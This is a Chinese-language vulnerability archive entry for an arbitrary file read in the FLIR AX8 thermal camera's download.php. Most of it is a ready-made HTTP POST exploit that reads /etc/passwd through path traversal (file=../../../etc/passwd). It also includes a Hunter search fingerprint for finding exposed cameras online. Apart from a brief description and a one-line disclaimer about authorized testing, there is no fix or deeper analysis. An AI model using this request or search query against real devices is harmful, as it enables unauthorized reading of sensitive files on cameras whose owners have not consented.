---
title: FLIR-AX8热成像仪download.php存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: FLIR AX8
published: '2024-10-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8284.html
biupoc_url: https://poc.biu.life/ti/Gp0v51VtPm8i7M70SPxGMPqOjBCNJfSILFwDiIunke5-u-XZYvS5uFw3ZWWqiY_S4QfULC9LNIeVq-xm9h051TxKIXVmhDXrb8DdbCwo5jXPiwo9qQ_N8xc
references: []
---

# FLIR-AX8热成像仪download.php存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gp0v51VtPm8i7M70SPxGMPqOjBCNJfSILFwDiIunke5-u-XZYvS5uFw3ZWWqiY_S4QfULC9LNIeVq-xm9h051TxKIXVmhDXrb8DdbCwo5jXPiwo9qQ_N8xc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：FLIR AX8
- **收录日期**：2024-10-08
- **PoC 状态**：Public

## 描述

美国菲力尔公司（TeledyneFLIR）专注于设计、开发、生产、营销和推广用于增强态势感知力的专业技术。该公司的FLIR-AX8热成像仪download.php存在任意文件读取漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。

## PoC

```http
# FLIR-AX8热成像仪download.php存在任意文件读取漏洞



FLIR-AX8热成像仪download.php存在任意文件读取漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。



## hunter



```javascript

web.icon=="f4370ff0b4763e18159cd7cdf36a4542"

```



## poc



```javascript

POST /download.php HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Connection: close

Cookie: ****

Upgrade-Insecure-Requests: 1

Priority: u=0, i

Content-Type: application/x-www-form-urlencoded

Content-Length: 24



file=../../../etc/passwd

```



![image-20240927202649846](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409272026907.png)
```

独立文件：[`pocs/2024/2024_flir-ax8热成像仪download-php存在任意文件读取漏洞.http`](../../pocs/2024/2024_flir-ax8热成像仪download-php存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8284.html
- 无
